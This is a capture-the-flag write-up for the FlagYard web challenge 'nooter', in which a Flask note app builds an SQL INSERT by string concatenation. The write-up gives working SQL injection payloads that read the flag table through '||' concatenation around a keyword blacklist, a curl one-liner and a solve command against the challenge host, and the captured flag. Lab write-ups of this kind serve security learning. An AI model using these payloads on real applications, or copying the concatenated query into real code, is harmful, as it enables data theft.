# nooter

## Category
Web (FlagYard, easy, 100 pts) — Flask + SQLite (source shipped: `files/app.py`)

## Summary
The sibling of `feedback` with one decisive difference: **the stored notes are re-rendered**.
`app.py` concatenates the note into the INSERT (only the username is parameterised) and then
immediately SELECTs the user's notes and passes them to the template:

```python
query = db.insert("INSERT INTO notes(username, notes) VALUES(?,'%s')" % note, session['username'])
...
notes = db.select("SELECT notes FROM notes WHERE username = ?", session['username'])
return render_template('home.html', ..., notes=notes, msg=msg)
```

So the injection is **in-band**: no oracle, no blind extraction — make the *stored* note equal the
flag and the page prints it. `blacklist()` (case-insensitive substring: `exec load blob glob union
join like match regexp in limit order hex where`) blocks `union`, so the classic UNION read is out;
concatenation is not blocked:

```sql
note = x'||(select flag from flag)||'y      -->  stored note = "xFlagY{...}y"
```

**Flag (this instance): `FlagY{d695ef54fc9bd8ca664193eb485c4721}`**

## Steps
1. `POST /register` (alphanumeric) → `POST /login` → home page with the note form.
2. `POST /` with `note = x'||(select flag from flag)||'y` → the response renders the note list,
   which now contains `xFlagY{d695ef54fc9bd8ca664193eb485c4721}y`.
3. Done — one request after login.

## Verification
Three agreeing views, plus clean controls from a **fresh user** (no leftover notes):

| request | result |
|---|---|
| read 1 `x'||(select flag from flag)||'y` | `FlagY{d695ef54fc9bd8ca664193eb485c4721}` |
| read 2 length-gated: `a'||(case when length((select flag from flag))=39 then (select flag from flag) else 'length-mismatch' end)||'b` | same flag (the CASE took the true branch, so the length is 39) |
| read 3 `GET /` with **no POST** | same flag — it is persisted in the DB, not reflected from my input |
| control: plain note | no flag |
| control: `case when 1=2 then (select flag from flag) else 'condition-false' end` | **no flag**, marker `condition-false` present (the CASE ran and chose the else branch) |
| control: `(select flag from nope)` | no flag, no error surfaced (the insert failed silently, `Something went wrong`) |
| control: payload containing `union` | `Forbidden word detected` (blacklist works as documented) |

Note the subtlety in the *first* run: on a user that already has injected notes, EVERY later page
render shows the flag (the earlier notes persist) — so controls must use a fresh account, which is
what the table above does.

## Reproduce
```bash
cd FLAG_YARD/nooter
python3 solve_nooter_local.py http://k9604aecf05c10236c77fa7a2ed5271ec.playat.flagyard.com
# manual:
#   curl -s -b cookies -d "note=x'||(select flag from flag)||'y" http://<host>/ | grep -o 'FlagY{[^}]*}'
```

## Techniques
`InsertSideSqlInjection` · `InBandReadViaStoredAndRenderedValue` · `BlacklistSubstringEvasion`
(no `union`/`where` needed — pure concatenation) · `FreshAccountForControls`.

## Flag
FlagY{d695ef54fc9bd8ca664193eb485c4721}
